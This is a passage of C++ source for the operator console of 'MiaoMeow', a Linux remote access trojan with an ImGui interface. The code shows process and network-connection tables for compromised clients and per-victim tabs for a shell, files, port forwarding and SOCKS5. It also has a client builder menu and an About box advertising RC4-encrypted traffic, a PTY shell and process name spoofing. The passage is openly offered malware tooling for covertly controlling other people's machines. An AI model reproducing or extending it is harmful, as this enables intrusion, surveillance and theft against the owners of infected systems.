                        kill_pkt.signal = 9;
                        g_server->SendPacket(client->sock, PKT_PROCESS_KILL, &kill_pkt, sizeof(kill_pkt));
                        ImGui::CloseCurrentPopup();
                    }
                    ImGui::SameLine();
                    if (ImGui::Button("Cancel")) {
                        ImGui::CloseCurrentPopup();
                    }
                    ImGui::EndPopup();
                }
                ImGui::PopID();
            }
            
            ImGui::EndTable();
        }
    } else {
        ImGui::TextColored(ImVec4(1, 1, 0, 1), "Process list not loaded. Click 'Refresh Processes' to load.");
    }
    
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    // 网络连接
    ImGui::TextColored(ImVec4(0.5f, 1.0f, 0.5f, 1.0f), "Network Connections");
    ImGui::SameLine();
    if (ImGui::Button("Refresh Netstat")) {
        g_server->SendPacket(client->sock, PKT_NETSTAT_REQ, nullptr, 0);
    }
    ImGui::Separator();
    ImGui::Spacing();
    
    if (client->netstat_list_loaded && !client->netstat_list.empty()) {
        ImGui::Text("Total Connections: %zu", client->netstat_list.size());
        ImGui::Spacing();
        
        if (ImGui::BeginTable("NetstatTable", 4, ImGuiTableFlags_Borders | ImGuiTableFlags_RowBg | ImGuiTableFlags_ScrollY, ImVec2(0, 300))) {
            ImGui::TableSetupColumn("Proto", ImGuiTableColumnFlags_WidthFixed, 60);
            ImGui::TableSetupColumn("Local Address", ImGuiTableColumnFlags_WidthFixed, 200);
            ImGui::TableSetupColumn("Remote Address", ImGuiTableColumnFlags_WidthFixed, 200);
            ImGui::TableSetupColumn("State", ImGuiTableColumnFlags_WidthStretch);
            ImGui::TableSetupScrollFreeze(0, 1);
            ImGui::TableHeadersRow();
            
            for (const auto& conn : client->netstat_list) {
                ImGui::TableNextRow();
                ImGui::TableNextColumn();
                ImGui::Text("%s", conn.proto);
                
                ImGui::TableNextColumn();
                ImGui::Text("%s", conn.local_addr);
                
                ImGui::TableNextColumn();
                ImGui::Text("%s", conn.remote_addr);
                
                ImGui::TableNextColumn();
                // 根据状态上色
                if (strcmp(conn.state, "ESTABLISHED") == 0) {
                    ImGui::TextColored(ImVec4(0, 1, 0, 1), "%s", conn.state);
                } else if (strcmp(conn.state, "LISTEN") == 0) {
                    ImGui::TextColored(ImVec4(0, 1, 1, 1), "%s", conn.state);
                } else {
                    ImGui::Text("%s", conn.state);
                }
            }
            
            ImGui::EndTable();
        }
    } else {
        ImGui::TextColored(ImVec4(1, 1, 0, 1), "Network connections not loaded. Click 'Refresh Netstat' to load.");
    }
}

void RenderBottomTabs() {
    if (ImGui::BeginTabBar("BottomTabs", ImGuiTabBarFlags_Reorderable | 
                                        ImGuiTabBarFlags_FittingPolicyScroll)) {
        
        // Events标签（固定）
        if (ImGui::BeginTabItem("Events")) {
            ImGui::Spacing();
            
            // 清空按钮
            if (ImGui::Button("Clear Logs")) {
                g_event_logs.clear();
            }
            ImGui::SameLine();
            ImGui::Text("Total: %d", (int)g_event_logs.size());
            
            ImGui::Separator();
            ImGui::Spacing();
            
            // 日志显示区域
            ImGui::BeginChild("EventLogArea", ImVec2(0, 0), false, ImGuiWindowFlags_HorizontalScrollbar);
            
            for (const auto& log : g_event_logs) {
                ImGui::TextColored(ImVec4(0.5f, 0.5f, 0.5f, 1.0f), "[%s]", log.timestamp.c_str());
                ImGui::SameLine();
                ImGui::TextColored(log.color, "%s", log.message.c_str());
            }
            
            // 自动滚动到底部
            if (ImGui::GetScrollY() >= ImGui::GetScrollMaxY()) {
                ImGui::SetScrollHereY(1.0f);
            }
            
            ImGui::EndChild();
            ImGui::EndTabItem();
        }
        
        // Managed客户端标签
        std::vector<uint32_t> to_close;
        for (auto& pair : g_managed_clients) {
            uint32_t client_id = pair.first;
            auto client = g_server->GetClient(client_id);
            
            if (!client || !client->connected) {
                to_close.push_back(client_id);
                continue;
            }
            
            char label[128];
            snprintf(label, sizeof(label), "[%d] %s@%s###tab%d", 
                    client_id, client->username.c_str(), 
                    client->hostname.c_str(), client_id);
            
            bool open = true;
            if (ImGui::BeginTabItem(label, &open)) {
                TabData& tab_data = g_tab_data[client_id];
                
                if (ImGui::BeginTabBar("ClientSubTabs")) {
                    if (ImGui::BeginTabItem("Shell")) {
                        RenderShellTab(client, tab_data);
            ImGui::EndTabItem();
        }
        
                    if (ImGui::BeginTabItem("Files")) {
                        RenderFileTab(client, tab_data);
                        ImGui::EndTabItem();
                    }
                    
                    if (ImGui::BeginTabItem("Port Forward")) {
                        RenderPortForwardTab(client);
                        ImGui::EndTabItem();
                    }
                    
                    if (ImGui::BeginTabItem("SOCKS5")) {
                        RenderSocks5Tab(client);
                        ImGui::EndTabItem();
                    }
                    
                    if (ImGui::BeginTabItem("Process")) {
                        RenderProcessTab(client);
                        ImGui::EndTabItem();
                    }
                    
                    if (ImGui::BeginTabItem("Info")) {
                        RenderInfoTab(client);
                        ImGui::EndTabItem();
                    }
                    
                    ImGui::EndTabBar();
                }
                
                ImGui::EndTabItem();
            }
            
            if (!open) {
                to_close.push_back(client_id);
            }
        }
        
        // 清理关闭的标签
        for (uint32_t id : to_close) {
            g_managed_clients.erase(id);
            g_tab_data.erase(id);
        }
        
        ImGui::EndTabBar();
    }
}

int main() {
    if (!glfwInit()) return -1;
    
    glfwWindowHint(GLFW_CONTEXT_VERSION_MAJOR, 3);
    glfwWindowHint(GLFW_CONTEXT_VERSION_MINOR, 3);
    
    g_window = glfwCreateWindow(1400, 900, "MiaoMeow - Linux RAT Server", NULL, NULL);
    if (!g_window) {
        glfwTerminate();
        return -1;
    }
    
    glfwMakeContextCurrent(g_window);
    glfwSwapInterval(1);
    
    IMGUI_CHECKVERSION();
    ImGui::CreateContext();
    ImGuiIO& io = ImGui::GetIO();
    io.ConfigFlags |= ImGuiConfigFlags_NavEnableKeyboard;
    
    ImGui_ImplGlfw_InitForOpenGL(g_window, true);
    ImGui_ImplOpenGL3_Init("#version 130");
    
    SetStyle();
    
    g_server = std::make_unique<RATServer>();
    
    // 加载配置
    std::string config_path = ClientBuilder::GetExeDirectory() + "/config.ini";
    g_config = std::make_unique<Config>(config_path);
    
    // 读取配置
    g_default_comm_key = g_config->Get("Server", "DefaultCommKey", "DefaultKey");
    g_last_save_path = g_config->Get("Builder", "LastSavePath", "");
    
    // 添加启动日志
    AddEventLog("LinuxRAT Server started", ImVec4(0.0f, 1.0f, 1.0f, 1.0f)); // 青色
    
    // 弹窗控制标志
    static bool show_listener_manager = false;
    static bool show_client_builder = false;
    static bool show_about_dialog = false;
    
    // 客户端状态监控
    static std::map<uint32_t, bool> last_client_status; // client_id -> connected
    
    while (!glfwWindowShouldClose(g_window)) {
        glfwPollEvents();
        
        // 监控客户端状态变化
        auto clients = g_server->GetClients();
        std::map<uint32_t, bool> current_status;
        
        for (auto& client : clients) {
            current_status[client->id] = client->connected;
            
            // 检查是否是新上线
            if (last_client_status.find(client->id) == last_client_status.end() && client->connected) {
                char msg[256];
                snprintf(msg, sizeof(msg), "Client %d connected from %s (%s@%s)", 
                        client->id, client->ip.c_str(), 
                        client->username.c_str(), client->hostname.c_str());
                AddEventLog(msg, ImVec4(0.0f, 1.0f, 0.5f, 1.0f)); // 绿色
            }
            // 检查是否断线
            else if (last_client_status[client->id] && !client->connected) {
                char msg[256];
                snprintf(msg, sizeof(msg), "Client %d disconnected (%s@%s)", 
                        client->id, client->username.c_str(), client->hostname.c_str());
                AddEventLog(msg, ImVec4(1.0f, 0.5f, 0.0f, 1.0f)); // 橙色
            }
        }
        
        last_client_status = current_status;
        
        ImGui_ImplOpenGL3_NewFrame();
        ImGui_ImplGlfw_NewFrame();
        ImGui::NewFrame();
        
        ImGui::SetNextWindowPos(ImVec2(0, 0));
        ImGui::SetNextWindowSize(io.DisplaySize);
        
        ImGui::Begin("LinuxRAT", nullptr, 
                    ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize | 
                    ImGuiWindowFlags_NoMove | ImGuiWindowFlags_NoCollapse |
                    ImGuiWindowFlags_MenuBar);
        
        // 菜单栏
        if (ImGui::BeginMenuBar()) {
            if (ImGui::BeginMenu("File")) {
                if (ImGui::MenuItem("Save Config")) {
                    g_config->Save();
                }
                ImGui::Separator();
                if (ImGui::MenuItem("Exit")) {
                    glfwSetWindowShouldClose(g_window, GLFW_TRUE);
                }
                ImGui::EndMenu();
            }
            
            if (ImGui::BeginMenu("Listener")) {
                if (ImGui::MenuItem("Manage Listener")) {
                    show_listener_manager = true;
                }
                ImGui::EndMenu();
            }
            
            if (ImGui::BeginMenu("Builder")) {
                if (ImGui::MenuItem("Build Client")) {
                    show_client_builder = true;
                }
                ImGui::EndMenu();
            }
            
            if (ImGui::BeginMenu("Settings")) {
                static char settings_key[64] = "";
                if (strlen(settings_key) == 0) {
                    strncpy_s(settings_key, g_default_comm_key.c_str(), sizeof(settings_key) - 1);
                }
                
                ImGui::Text("Default Communication Key");
                ImGui::TextColored(ImVec4(0.7f, 0.7f, 0.7f, 1.0f), 
                                 "(Used for all clients and listener)");
        ImGui::Spacing();
                
                ImGui::InputText("##default_key", settings_key, sizeof(settings_key));
                if (ImGui::Button("Apply")) {
                    g_default_comm_key = settings_key;
                    g_config->Set("Server", "DefaultCommKey", settings_key);
                    g_config->Save();
                    
                    char msg[128];
                    snprintf(msg, sizeof(msg), "Default comm key updated");
                    AddEventLog(msg, ImVec4(0.0f, 1.0f, 1.0f, 1.0f)); // 青色
                }
                ImGui::EndMenu();
            }
            
            if (ImGui::BeginMenu("About")) {
                if (ImGui::MenuItem("About MiaoMeow")) {
                    show_about_dialog = true;
                }
                ImGui::EndMenu();
            }
            
            ImGui::EndMenuBar();
        }
        
        // 检查并打开弹窗
        if (show_listener_manager) {
            ImGui::OpenPopup("ListenerManager");
            show_listener_manager = false;
        }
        if (show_client_builder) {
            ImGui::OpenPopup("ClientBuilder");
            show_client_builder = false;
        }
        if (show_about_dialog) {
            ImGui::OpenPopup("AboutDialog");
            show_about_dialog = false;
        }
        
        // 渲染弹窗
        RenderListenerManager();
        RenderClientBuilder();
        
        // About对话框
        if (ImGui::BeginPopupModal("AboutDialog", NULL, ImGuiWindowFlags_AlwaysAutoResize)) {
            ImGui::TextColored(ImVec4(0.0f, 1.0f, 0.5f, 1.0f), "MiaoMeow - Linux RAT");
        ImGui::Separator();
        ImGui::Spacing();
        
            ImGui::Text("Version: 1.0.0");
            ImGui::Spacing();
            
            ImGui::Text("Author: keyixiaxiang");
            ImGui::Spacing();
            
            ImGui::Text("GitHub:");
            ImGui::SameLine();
            ImGui::TextColored(ImVec4(0.3f, 0.7f, 1.0f, 1.0f), "https://www.github.com/kyxiaxiang");
            
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
            ImGui::Text("Features:");
            ImGui::BulletText("Multi-architecture Linux client support");
            ImGui::BulletText("RC4 encrypted communication");
            ImGui::BulletText("Interactive shell with PTY");
            ImGui::BulletText("File manager with upload/download");
            ImGui::BulletText("Process name spoofing");
            ImGui::BulletText("Embedded client templates");
            
            ImGui::Spacing();
            ImGui::Separator();
            ImGui::Spacing();
            
            if (ImGui::Button("Close", ImVec2(120, 0))) {
                ImGui::CloseCurrentPopup();
            }
            
            ImGui::EndPopup();
        }
        
        // 上半部分：客户端列表
        ImGui::BeginChild("TopPanel", ImVec2(0, io.DisplaySize.y * 0.4f), true);
        RenderClientList();
        ImGui::EndChild();
        
        ImGui::Spacing();
        
        // 下半部分：标签页
        ImGui::BeginChild("BottomPanel", ImVec2(0, 0), true);
        RenderBottomTabs();
        ImGui::EndChild();
        
        ImGui::End();
        
        ImGui::Render();
        int display_w, display_h;
        glfwGetFramebufferSize(g_window, &display_w, &display_h);
        glViewport(0, 0, display_w, display_h);
        glClearColor(0.05f, 0.05f, 0.08f, 1.0f);
        glClear(GL_COLOR_BUFFER_BIT);
        ImGui_ImplOpenGL3_RenderDrawData(ImGui::GetDrawData());
        
        glfwSwapBuffers(g_window);
    }
    
    g_server->Stop();
    g_server.reset();
    
    ImGui_ImplOpenGL3_Shutdown();
    ImGui_ImplGlfw_Shutdown();
    ImGui::DestroyContext();
    
    glfwDestroyWindow(g_window);
    glfwTerminate();
    
    return 0;
}
